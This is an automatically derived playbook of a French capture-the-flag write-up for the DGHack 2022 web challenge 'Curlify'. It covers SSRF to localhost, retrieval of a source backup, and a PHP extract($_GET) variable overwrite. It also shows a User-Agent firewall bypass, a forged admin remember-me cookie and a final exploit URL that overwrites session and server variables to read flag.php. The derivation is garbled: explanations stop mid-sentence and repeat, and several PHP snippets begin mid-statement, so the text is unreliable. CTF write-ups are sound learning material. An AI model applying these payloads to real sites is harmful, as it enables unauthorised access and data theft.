# Curlify

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83B8FD2EFE2D6E51`
> Repository: apoirrier/CTFs-writeups
> Original path: DGHack2022/Web/Curlify.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2022/Web/Curlify.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** DGHack 2022
**Difficulty:** 

## Description

Je ne sais pas par où commencer, je regarde donc les sources: J'apprends d'une part que c'est un site en PHP, d'autre part l'existence d'une page dev.php grâce au commentaire. Je regarde cette page : Impossible d'y accéder depuis l'extérieur du réseau local. Comme le formulaire permet d'effectuer des requêtes curl, on peut supposer que la requête effectuée est depuis le même serveur. Ainsi, en espérant que le serveur ne soit pas derrière un reverse proxy, on peut avoir accès à la page dev en envoyant https://localhost/dev.php/. Le résultat obtenu est Not implemented yet. Peut-être que seul le protocol http est implémenté ? On teste avec http://localhost/dev.php/. On obtient un résultat ! Cela nous indique que le code du site est situé à /536707b92. On peut donc y accéder, en essayant je vois que je peux y accéder directement (sans passer curlify). En suivant les redirections, on arrive s

## Concept

Reproduce the documented solution for Curlify and recover the flag.

## Objective

Reproduce the documented solution for Curlify and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Début du challenge
- Début du challenge (command 2)
- Code source
- Comment afficher le flag ?

## Tools

curl, wget

## Phases

### analysis: Début du challenge

Je ne sais pas par où commencer, je regarde donc les sources: J'apprends d'une part que c'est un site en PHP, d'autre part l'existence d'une page dev.php grâce au commentaire. Je regarde cette page : Impossible d'y accéder depuis l'extérieur du réseau local. Comme le formulaire permet d'effectuer des requêtes curl, on peut supposer que la requête effectuée est depuis le même serveur. Ainsi, en espérant que le serveur ne soit pas derrière un reverse proxy, on peut avoir accès à la page dev en env

Documented artifact:

    
        
            
                
                    
                        
                            Home
                        
                        -->
                        Developer panel-->
                        -->
                    
                
            

            
                Curlify me
                
                    
                        
                            
                                <input name="url" class="input" type="text" pla

### analysis: Début du challenge (command 2)

Je ne sais pas par où commencer, je regarde donc les sources: J'apprends d'une part que c'est un site en PHP, d'autre part l'existence d'une page dev.php grâce au commentaire. Je regarde cette page : Impossible d'y accéder depuis l'extérieur du réseau local. Comme le formulaire permet d'effectuer des requêtes curl, on peut supposer que la requête effectuée est depuis le même serveur. Ainsi, en espérant que le serveur ne soit pas derrière un reverse proxy, on peut avoir accès à la page dev en env

```bash
wget https://curlify.chall.malicecyber.com/536707b92/Code.zip.bak -O Code.zip
unzip Code.zip
```

### exploitation: Code source

On a donc accès au code source du site web. La structure est la suivante : Il semblerait qu'il s'agisse du code pour /admin_panel. On voit également où se trouve le flag dans users_prefs/flag.php.

Documented artifact:
admin_panel
|-- tasks
|   |-- .htaccess
|-- users_prefs
|   |-- en-EN.php
|   |-- flag.php
|   |-- fr-FR.php
|   |-- us-US.php
|-- create_task.php
|-- database.sql
|-- db.php
|-- firewall.php
|-- index.php
|-- prefs.php
|-- task.php
|-- TODO.txt
|-- users.php
|-- utils.php

### flag_recovery: Comment afficher le flag ?

J'ai parcouru la plupart des fichiers, et je n'ai vu qu'une seule manière d'afficher le flag : via la création de tâches. Cette fonction crée un fichier tasks/task_xx.txt où xx est un numéro de tâche. Si un utilisateur est connecté ($_SESSION["user_id"] existe), les préférences _SESSION["user_prefs"] sont affichées. Comme le flag est dans le dossier des préférences, on peut sûrement l'afficher de cette manière. Il y a donc deux objectifs : 1) se connecter et choisir ses préférences comme flag; 2

```php
Missing value ' . $el . '.';
        }

        $ticket_id = strval(random_int(0, 9999));
        $dt = new DateTime();
        $date = $dt->format('Y-m-d H:i:s');

        $filename = "task_$ticket_id.txt";
        $fp = fopen(__DIR__ . "/tasks/" . $filename, "w+");

        $users = new User();
        $list_username = $users->get_all_username();
        $list_type = array("incident", "bug", "vulnerability", "request");

        if (!in_array($_POST["author"], $list_username) || !in_array($_POST["type"], $list_type) || !in_array($_POST["assignee"], $list_username))
            return 'Invalid data';
        else {
            $content = "=== Ticket N° $ticket_id ===\n";
            $content .= "Creation Date: $date\n";
            if ($_SESSION["userid"]) {
                $content .= "UserId: " . $_SESSION["userid"] . "\n";
                if ($_SESSION["user_prefs"]) $content .= "Preferences: " . $_SESSION["user_prefs"] . "\n";
            }
            $content .= "Author: " . $_POST["author"] . "\n";
            $content .= "Assignee: " . $_POST["assignee"] . "\n";
            $content .= "Description: " . $_POST["description"] . "\n";
        }

        fwrite($fp, $content);
        fclose($fp);

        return '
                Ticket with id ' . $ticket_id . ' created
                Your ticket will be treated and removed in a few seconds (estimated time: ~5 seconds)
            ';
    }
}
?>
```

### analysis: Devenir utilisateur

Analysons maintenant index.php : On remarque plusieurs choses sur cette page : on ne peut y accéder que par le curlify étant donné qu'il y a une vérification de l'IP; il y a un pare-feu inclus; une fois ces deux vérifications passées, le code arrive sur une commande vulnérable : extract($_GET);. En effet, cela permet de donner une valeur choisie à n'importe quelle variable grâce aux arguments passés dans l'URL. Le code dans la condition if (isset($source)) permet ainsi d'afficher n'importe quel

```php
Internal Access Only !';
else {
    session_start();

    if ($WAF_ENABLED)
        include_once "firewall.php";

    extract($_GET);

    if (isset($source)) {
        $path = realpath("/var/www/html/admin_panel/" . $source);
        if (strpos($path, "/var/www/html/admin_panel/") === 0 && !strpos($path, "flag.php")) {
            show_source("/var/www/html/admin_panel/" . $source);
            die();
        }
    }

    $users = new User();

    if (isset($_POST["username"]) && !empty($_POST["username"])) {
        $username = $_POST["username"];
        $userinfo = $users->get_user_info_by_username($username);
        if (isset($_POST["password"]) && !empty($_POST["password"])) {
            if ($userinfo) {
                if (password_verify(($_POST["password"]), $userinfo["password"])) {
                    $_SESSION["isConnected"] = 1;
                    $_SESSION["userid"] = $userinfo["userid"];
                    $_SESSION["username"] = $userinfo["username"];
                } else {
                    $output = 'Login / password does not match';
                }
            } else {
                $output = 'Invalid Username/Password provided';
            }
        } elseif (isset($_COOKIE["remember_me"]) && !empty($_COOKIE["remember_me"])) {
            if ($userinfo) {
                if ($_COOKIE["remember_me"] === generate_remember_me_cookie($username)) {
                    $_SESSION["isConnected"] = 1;
                    $_SESSION["username"] = $userinfo["username"];
                    $_SESSION["user_prefs"] = get_prefs($userinfo["username"], $_SERVER["HTTP_ACCEPT_LANGUAGE"], $DEFAULT_LANGUAGE);
                } else
                    $output = 'Invalid remember_me cookie';
            } else
                $output = 'Invalid Username provided';
        } else
            $output = 'Access Denied';
    } else
        $output = 'Access Denied';

    if (!$output) {
        $output = 'Welcome back ' . $_SESSION["username"] . '';
    }

    //include "task.php";

}

?>

    
        
            
                
                    
                        
                            Home
                        
                        
                            Tasks
                        
                        
                            Tasks creation
                        
                    
                
            

            
                        
                            '.$output.'
                        
                    ';
            ?>
```

### analysis: Pare-feu

Le code du pare-feu est simple : Il suffit donc d'avoir comme User-Agent la valeur DGHACK/1.0 (Curlify). Pour cela, j'ai configuré un nouvel appareil dans mon navigateur (Google Chrome) et effectué les requêtes depuis cet appareil virtuel. Pour cela, dans l'inspecteur, je clique sur l'icône rouages en haut à droite (flèche rouge) : Cela me permet d'ajouter un nouvel appareil et d'accéder à la page admin_panel, en appuyant sur l'icône Appareils (flèche bleue sur l'image ci-dessus) :

```php
Blocked by WAF !');
```

### analysis: Devenir admin

Pour devenir administrateur, je dois ou bien récupérer le mot de passe de l'administrateur, ou bien récupérer son cookie. Comme le mot de passe est haché, on va avoir du mal à récupérer son mot de passe depuis la base de données. Je m'oriente donc vers une récupération d'un cookie admin. La fonction de génération de cookie est la suivante dans utils.php: Cookie : admind7a988e11680f9e151f6f46808690d5ca. A noter qu'on aurait également pu trouver la valeur de $SECRET_KEY en regardant le code source

```php
function generate_remember_me_cookie($user) {
    return $user.md5('$SECRET_KEY');
}
```

### analysis: Sélectionner ses préférences

L'objectif est de mettre ses préférences de manière à ce que $_SESSION["user_prefs"] contienne le flag. C'est la ligne suivante qui effectue cela : La fonction get_prefs étant définie dans prefs.php : Ainsi, si on met flag.php comme valeur pour $DEFAULT_LANGUAGE et n'importe quelle valeur différente de fr-FR, en-EN et us-US pour $_SERVER["HTTP_ACCEPT_LANGUAGE"], on obtient le flag dans $_SESSION["user_prefs"]. Notre URL de connexion devient alors : On a aussi rajouté _SESSION[userid] pour que le

```php
$_SESSION["user_prefs"] = get_prefs($userinfo["username"], $_SERVER["HTTP_ACCEPT_LANGUAGE"], $DEFAULT_LANGUAGE);
```

### analysis: Sélectionner ses préférences (command 2)

L'objectif est de mettre ses préférences de manière à ce que $_SESSION["user_prefs"] contienne le flag. C'est la ligne suivante qui effectue cela : La fonction get_prefs étant définie dans prefs.php : Ainsi, si on met flag.php comme valeur pour $DEFAULT_LANGUAGE et n'importe quelle valeur différente de fr-FR, en-EN et us-US pour $_SERVER["HTTP_ACCEPT_LANGUAGE"], on obtient le flag dans $_SESSION["user_prefs"]. Notre URL de connexion devient alors : On a aussi rajouté _SESSION[userid] pour que le

```php
function get_prefs($user, $prefs, $lang) {
    switch ($prefs) {
        case "fr-FR":
            include(__DIR__."/user_prefs/fr-FR.php");
            break;
        case "en-EN":
            include(__DIR__."/user_prefs/en-EN.php");
            break;
        case "us-US":
            include(__DIR__."/user_prefs/us-US.php");
            break;
        default:
            return file_get_contents(__DIR__."/user_prefs/$lang");
    }
}
```

### analysis: Sélectionner ses préférences (command 3)

L'objectif est de mettre ses préférences de manière à ce que $_SESSION["user_prefs"] contienne le flag. C'est la ligne suivante qui effectue cela : La fonction get_prefs étant définie dans prefs.php : Ainsi, si on met flag.php comme valeur pour $DEFAULT_LANGUAGE et n'importe quelle valeur différente de fr-FR, en-EN et us-US pour $_SERVER["HTTP_ACCEPT_LANGUAGE"], on obtient le flag dans $_SESSION["user_prefs"]. Notre URL de connexion devient alors : On a aussi rajouté _SESSION[userid] pour que le

Documented artifact:
http://localhost/admin_panel/?_POST[username]=admin&_COOKIE[remember_me]=admin7a988e11680f9e151f6f46808690d5ca&_SERVER[HTTP_ACCEPT_LANGUAGE]=HH&DEFAULT_LANGUAGE=flag.php&_SESSION[userid]=admin

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `DGHack2022/Web/Curlify.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/DGHack2022/Web/Curlify.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
